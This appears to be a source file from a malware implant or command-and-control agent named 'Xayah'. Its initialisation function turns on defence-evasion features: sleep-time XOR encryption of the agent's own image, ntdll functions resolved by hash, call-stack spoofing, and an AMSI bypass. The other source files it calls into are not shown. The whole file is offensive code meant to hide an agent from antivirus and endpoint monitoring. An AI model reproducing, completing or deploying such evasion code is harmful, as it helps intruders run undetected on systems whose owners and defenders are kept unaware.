/*
 * Evasion.c: Wire sleep / spoof / bypass into agent init
 */

#include <Xayah.h>
#include <Evasion.h>
#include <Win32.h>
#include <Hashes.h>
#include <Debug.h>

/* from Sleep.c / Spoof.c / Bypass.c */
VOID SleepInitImage( VOID );
BOOL SpoofInit( VOID );
BOOL BypassInit( VOID );

XAYAH BOOL EvasionInit( VOID )
{
    NAMESPACE_XAYAH

    XDBG( "EvasionInit: start" );

    SleepInitImage();
    XDBG( "EvasionInit: SleepInitImage done" );

    /* Direct ntdll pointers for sleep (valid while image is XOR-encrypted) */
    Instance->Win32.NtProtectDirect =
        LdrFunction( Instance->Modules.Ntdll, HASH_NTPROTECTVIRTUALMEM );
    Instance->Win32.NtDelayDirect =
        LdrFunction( Instance->Modules.Ntdll, HASH_NTDELAYEXECUTION );
    Instance->Win32.NtAllocateDirect =
        LdrFunction( Instance->Modules.Ntdll, HASH_NTALLOCATEVIRTUALMEMORY );
    Instance->Win32.NtFreeDirect =
        LdrFunction( Instance->Modules.Ntdll, HASH_NTFREEVIRTUALMEMORY );

    SpoofInit();
    XDBG( "EvasionInit: SpoofInit done" );

    BypassInit();   /* best-effort: non-fatal if AMSI absent */
    XDBG( "EvasionInit done" );
    return TRUE;
}
